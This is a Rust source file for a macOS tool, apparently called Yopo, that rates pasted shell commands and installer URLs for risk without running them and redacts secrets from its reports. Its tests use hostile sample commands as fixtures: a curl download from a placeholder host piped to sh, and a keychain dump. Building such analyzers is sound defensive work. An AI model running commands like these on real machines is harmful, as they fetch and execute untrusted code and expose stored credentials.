mod discovery;
mod inspection;
use std::ffi::{CString, OsString, c_char};
use yopo_rs::{LIMIT, check};

type Receive = unsafe extern "C" fn(*const u8, usize, *mut std::ffi::c_void);
unsafe extern "C" {
    fn read_clipboard(receive: Receive, out: *mut std::ffi::c_void, fixture: bool) -> bool;
    fn workspace_next(receive: Receive, out: *mut std::ffi::c_void) -> i32;
    fn workspace_exit_code() -> i32;
    fn workspace_revision() -> u64;
    fn workspace_begin_inspection() -> u64;
    fn workspace_finish_inspection(
        revision: u64,
        text: *const c_char,
        details: *const c_char,
        code: i32,
    );
    fn workspace_report(text: *const c_char, details: *const c_char, inspect: bool, code: i32);
}

// AppKit calls this synchronously while its NSData and the caller's Vec are live.
unsafe extern "C" fn receive(data: *const u8, len: usize, out: *mut std::ffi::c_void) {
    if len > LIMIT || len == 0 {
        return;
    }
    unsafe {
        (*out.cast::<Vec<u8>>()).extend_from_slice(std::slice::from_raw_parts(data, len));
    }
}

enum Mode {
    Manual,
    Clipboard(bool),
    Inspect,
    Json,
    Markdown,
    Help,
    Usage,
}
fn mode(args: &[OsString]) -> Mode {
    match args {
        [] => Mode::Manual,
        [arg] if arg == "--clipboard" => Mode::Clipboard(false),
        [arg, flag] if arg == "--clipboard" && flag == "--details" => Mode::Clipboard(true),
        [arg, flag] if arg == "--clipboard" && flag == "--inspect" => Mode::Inspect,
        [arg, flag] if arg == "--clipboard" && flag == "--json" => Mode::Json,
        [arg, flag] if arg == "--clipboard" && flag == "--markdown" => Mode::Markdown,
        [arg] if arg == "--help" || arg == "-h" => Mode::Help,
        _ => Mode::Usage,
    }
}
fn run(mode: Mode, read: impl FnOnce(&mut Vec<u8>) -> bool) -> i32 {
    let mut bytes = Vec::<u8>::new();

    match mode {
        Mode::Usage | Mode::Help => {
            eprintln!(
                "yopo-rs               Open a window to drop an HTTPS link or analyze a command.\nyopo-rs --clipboard   Read one URL or command from the clipboard.\nyopo-rs --stdin       Read it from standard input instead. Takes the same options.\n  --details          Show decoded text, which may contain secrets.\n  --json, --markdown  Write a redacted report to stdout.\n  --inspect           Prompt before downloading over HTTPS in the sandbox.\nThe initial check runs offline. Yopo never executes the command."
            );
            if matches!(mode, Mode::Help) {
                eprintln!(
                    "App Sandbox for inspection: {}",
                    if unsafe { inspection::sandbox_active() } {
                        "active"
                    } else {
                        "unavailable"
                    }
                );
            }
            return if matches!(mode, Mode::Help) { 0 } else { 2 };
        }
        Mode::Clipboard(_) | Mode::Inspect | Mode::Json | Mode::Markdown => {
            if !read(&mut bytes) {
                eprintln!(
                    "Could not read text. Provide up to 256 KiB, or run yopo-rs without arguments to drop a link or paste text."
                );
                return 2;
            }
        }
        Mode::Manual => return workspace(),
    }
    let report = check(std::str::from_utf8(&bytes).unwrap_or_default());
    drop(bytes);
    if matches!(mode, Mode::Json | Mode::Markdown) {
        if matches!(mode, Mode::Json) {
            println!("{}", report.export());
        } else {
            print!("{}", report.markdown());
        }
        return report.code();
    }
    let message = report.render();
    let available = report.target().is_some() && unsafe { inspection::sandbox_active() };
    let request = {
        eprintln!("{message}");
        if matches!(mode, Mode::Clipboard(true)) {
            if let Some(details) = report.render_details() {
                eprintln!("\n{details}");
            }
        } else if report.render_details().is_some() {
            eprintln!(
                "\nDecoded text is available. Use --clipboard --details to view it if it contains no secrets."
            );
        }
        if matches!(mode, Mode::Inspect) && !available {
            eprintln!(
                "Inspection unavailable. Use a single supported literal HTTPS URL and a build with App Sandbox enabled."
            );
            return if report.code() == 2 {
                2
            } else {
                report.code().max(10)
            };
        }
        if available && !matches!(mode, Mode::Inspect) {
            eprintln!("Use --clipboard --inspect to request a source inspection.");
        }
        matches!(mode, Mode::Inspect)
    };
    if request {
        if let Some(inspected) = inspection::inspect(&report) {
            eprintln!("\n{}\n{}", inspected.risk, inspected.summary);
            return inspected.code;
        }
        eprintln!("Inspection canceled. Remote content is unchecked.");
    }
    report.code()
}
fn workspace_payload(
    report: &yopo_rs::Report,
    inspected: Option<&inspection::Inspection>,
) -> (String, serde_json::Value, i32) {
    let mut text = report.render();
    let mut code = report.code();
    let mut export = report.export();
    let mut markdown = report.markdown();
    let mut view = report.local_view();
    if let Some(remote) = inspected {
        let original = if report.is_url() {
            "Original URL"
        } else {
            "Original command"
        };
        let overall = remote.risk;
        let guide = if remote.view.is_null() {
            view["retry"] = serde_json::json!(true);
            "Content unchecked. Inspect again to retry."
        } else {
            "Open Steps for the installer preview and potential effects."
        };
        view["shareText"] = serde_json::json!(format!(
            "{overall}\n{original}\n{text}\n\n{}",
            remote.summary
        ));
        // Keep the original high-risk warning ahead of any reassuring digest match.
        text = if report.code() == 11 {
            format!("{text}\n\n{guide}\n\n{}", remote.summary)
        } else {
            format!(
                "{overall}\n{guide}\n\n{}\n\n{original} · offline assessment\n{text}",
                remote.summary
            )
        };
        export["combinedRisk"] = serde_json::json!(overall);
        markdown = format!("# Yopo · {overall}\n\n## {original}\n\n{markdown}");
        code = remote.code;
        export["inspection"] = remote.export.clone();
        view["inspection"] = remote.view.clone();
        markdown.push_str(&remote.markdown);
    }
    view["json"] = serde_json::json!(serde_json::to_string_pretty(&export).expect("report JSON"));
    view["markdown"] = serde_json::json!(markdown);
    (text, view, code)
}

fn present(report: &yopo_rs::Report, inspection: Option<(u64, &inspection::Inspection)>) {
    let inspected = inspection.map(|(_, result)| result);
    let (mut text, view, code) = workspace_payload(report, inspected);
    let available =
        inspected.is_none() && report.target().is_some() && unsafe { inspection::sandbox_active() };
    if report.is_url() && inspected.is_none() && report.target().is_some() {
        text.push_str(if available {
            "\n\nFor a website, choose Discover commands… (experimental, untrusted). For a direct installer link, choose Inspect source…"
        } else {
            "\n\nInspection requires a sandboxed build of Yopo."
        });
    }
    let text = CString::new(text).expect("static report text");
    let payload = CString::new(view.to_string()).expect("escaped JSON");
    unsafe {
        if let Some((revision, _)) = inspection {
            workspace_finish_inspection(revision, text.as_ptr(), payload.as_ptr(), code);
        } else {
            workspace_report(text.as_ptr(), payload.as_ptr(), available, code);
        }
    }
}

// Distinguish a stale dialog from a cancellation for the current sample.
fn current_approval<T>(asked: u64, current: u64, approval: Option<T>) -> Option<Option<T>> {
    (asked == current).then_some(approval)
}

fn workspace() -> i32 {
    let mut current: Option<std::sync::Arc<yopo_rs::Report>> = None;
    loop {
        let mut bytes = Vec::<u8>::new();
        // AppKit copies the input during this call and never retains the pointer.
        match unsafe { workspace_next(receive, std::ptr::from_mut(&mut bytes).cast()) } {
            action @ (1 | 7 | 9) => {
                let input = std::str::from_utf8(&bytes).unwrap_or_default();
                let report =
                    if action == 7 || (action == 9 && yopo_rs::selection_is_applescript(input)) {
                        yopo_rs::check_applescript(input)
                    } else {
                        check(input)
                    };
                present(&report, None);
                current = Some(std::sync::Arc::new(report));
            }
            8 => {
                let Some(report) = current.as_ref() else {
                    continue;
                };
                // The dialog confirms the sample on screen when it opened. If
                // the sample changed meanwhile, the answer is for another one.
                let asked = unsafe { workspace_revision() };
                let Some(page) = inspection::approve_page(report) else {
                    continue;
                };
                if unsafe { workspace_revision() } != asked {
                    continue;
                }
                let revision = unsafe { workspace_begin_inspection() };
                std::thread::spawn(move || {
                    let result = CString::new(page.discover().to_string()).unwrap();
                    unsafe {
                        workspace_finish_inspection(
                            revision,
                            c"Discover install commands".as_ptr(),
                            result.as_ptr(),
                            10,
                        )
                    };
                });
            }
            2 => {
                if let Some(report) = current.as_ref() {
                    let asked = unsafe { workspace_revision() };
                    let approval = inspection::approve(report);
                    let Some(approval) =
                        current_approval(asked, unsafe { workspace_revision() }, approval)
                    else {
                        continue;
                    };
                    let Some(request) = approval else {
                        let (text, view, code) = workspace_payload(report, None);
                        let message = CString::new(format!(
                            "Inspection canceled. Remote content is unchecked.\n{text}"
                        ))
                        .unwrap();
                        let payload = CString::new(view.to_string()).unwrap();
                        unsafe { workspace_report(message.as_ptr(), payload.as_ptr(), true, code) };
                        continue;
                    };
                    let revision = unsafe { workspace_begin_inspection() };
                    let report = std::sync::Arc::clone(report);
                    std::thread::spawn(move || {
                        let result = request.run();
                        present(&report, Some((revision, &result)));
                    });
                }
            }
            _ => return unsafe { workspace_exit_code() },
        }
    }
}
/// Ask the bundled parser helper to run one operation. `None` when it is
/// missing, too slow, or its reply is empty.
fn helper(operation: i32, input: &[u8]) -> Option<Vec<u8>> {
    type Reply = unsafe extern "C" fn(*const u8, usize, *mut std::ffi::c_void);
    unsafe extern "C" {
        fn yopo_parser_request(
            operation: i32,
            bytes: *const u8,
            len: usize,
            receive: Reply,
            out: *mut std::ffi::c_void,
        ) -> bool;
    }
    // Called synchronously while the reply and the Vec are both live.
    unsafe extern "C" fn keep(data: *const u8, len: usize, out: *mut std::ffi::c_void) {
        unsafe {
            (*out.cast::<Vec<u8>>()).extend_from_slice(std::slice::from_raw_parts(data, len));
        }
    }
    let mut reply = Vec::<u8>::new();
    unsafe {
        yopo_parser_request(
            operation,
            input.as_ptr(),
            input.len(),
            keep,
            std::ptr::from_mut(&mut reply).cast(),
        )
    }
    .then_some(reply)
}

/// Read at most the input limit from standard input. Longer or empty input is refused.
fn read_stdin(out: &mut Vec<u8>) -> bool {
    use std::io::Read;
    let read = std::io::stdin()
        .lock()
        .take(LIMIT as u64 + 1)
        .read_to_end(out);
    if read.is_err() || out.is_empty() || out.len() > LIMIT {
        out.clear();
        return false;
    }
    true
}

fn main() {
    let mut args: Vec<_> = std::env::args_os().skip(1).collect();
    // `--stdin` takes the same options as `--clipboard` and differs only in the source.
    let stdin = args.first().is_some_and(|arg| arg == "--stdin");
    if stdin {
        args[0] = "--clipboard".into();
    }
    let mode = mode(&args);
    // A release build parses untrusted text only while the kernel confines it.
    if !cfg!(debug_assertions)
        && !matches!(mode, Mode::Help | Mode::Usage)
        && !unsafe { inspection::sandbox_enforced() }
    {
        eprintln!(
            "Not analyzed. This build is not running in App Sandbox. Open the signed Yopo app, or run the yopo-rs binary inside it."
        );
        std::process::exit(2);
    }
    // Release builds never run the C parsers in this process, which holds the
    // network and the Slack webhook. Debug builds parse here so tests need no bundle.
    if !cfg!(debug_assertions) {
        yopo_rs::route::install(helper);
    }
    std::process::exit(run(mode, |out| {
        if stdin {
            read_stdin(out)
        } else {
            unsafe { read_clipboard(receive, std::ptr::from_mut(out).cast(), false) }
        }
    }));
}

#[cfg(test)]
mod tests {
    use super::*;
    #[test]
    fn confirmation_results_are_discarded_when_sample_changes() {
        assert_eq!(current_approval(1, 2, Some("approved")), None);
        assert_eq!(current_approval::<()>(1, 2, None), None);
        assert_eq!(
            current_approval(1, 1, Some("approved")),
            Some(Some("approved"))
        );
        assert_eq!(current_approval::<()>(1, 1, None), Some(None));
    }

    #[test]
    fn local_views_are_never_exported() {
        let report = check("curl https://get.invalid/private | sh");
        let insp = inspection::review(b"security dump-keychain # SECRET").unwrap();
        let (message, view, code) = workspace_payload(&report, Some(&insp));
        assert!(message.starts_with("High risk"));
        assert_eq!(code, 11);
        assert!(
            view["inspection"]["source"]
                .as_str()
                .unwrap()
                .contains("SECRET")
        );
        let json = view["json"].as_str().unwrap();
        let data: serde_json::Value = serde_json::from_str(json).unwrap();
        assert_eq!(data["combinedRisk"], "High risk");
        assert_eq!(data["inspection"]["sha256"].as_str().unwrap().len(), 64);
        for text in [json, view["markdown"].as_str().unwrap(), &message] {
            for token in [
                "SECRET",
                "get.invalid",
                "get[.]invalid",
                "/private",
                "dump-keychain",
            ] {
                assert!(!text.contains(token));
            }
        }
    }
    #[test]
    fn explicit_inspection_unavailable_does_not_report_success() {
        // An ineligible target must never open a prompt, including in a signed test build.
        assert_eq!(
            run(Mode::Inspect, |data| {
                data.extend_from_slice(b"echo ok");
                true
            }),
            10
        );
        if !unsafe { inspection::sandbox_active() } {
            assert_eq!(
                run(Mode::Inspect, |data| {
                    data.extend_from_slice(b"curl https://sh.rustup.rs | sh");
                    true
                }),
                10
            );
        }
    }

    #[test]
    fn selections_route_locally() {
        assert!(yopo_rs::selection_is_applescript(
            "tell application \"Finder\" to activate"
        ));
        for input in [
            "https://brew.sh/",
            "plain text",
            "curl https://sh.rustup.rs | sh",
            "osascript -e 'display dialog \"hi\"'",
        ] {
            assert!(!yopo_rs::selection_is_applescript(input));
        }
    }

    #[test]
    fn clipboard_accepts_a_plain_installer_link() {
        for (url, expected) in [
            ("https://sh.rustup.rs", 10),
            (
                "https://raw.githubusercontent.com/nvm-sh/nvm/v0.40.3/install.sh",
                11,
            ),
        ] {
            assert_eq!(
                run(Mode::Clipboard(false), |out| {
                    out.extend_from_slice(url.as_bytes());
                    true
                }),
                expected
            );
        }
    }

    #[test]
    fn clipboard_is_explicit() {
        assert_eq!(run(mode(&["--help".into()]), |_| panic!()), 0);
        assert_eq!(
            run(mode(&["--clipboard".into(), "extra".into()]), |_| panic!()),
            2
        );
        assert_eq!(run(Mode::Clipboard(false), |_| false), 2);
        assert_eq!(run(Mode::Clipboard(false), |_| true), 2);
        let mut reads = 0;
        assert_eq!(
            run(Mode::Clipboard(false), |out| {
                reads += 1;
                out.extend_from_slice(b"echo hello");
                true
            }),
            0
        );
        assert_eq!(reads, 1);
    }
    #[test]
    #[ignore = "requires a macOS GUI session, uses a unique private pasteboard"]
    fn private_pasteboard() {
        let mut bytes = Vec::<u8>::new();
        assert!(unsafe { read_clipboard(receive, std::ptr::from_mut(&mut bytes).cast(), true) });
        assert_eq!(bytes, b"echo hello");
    }
}
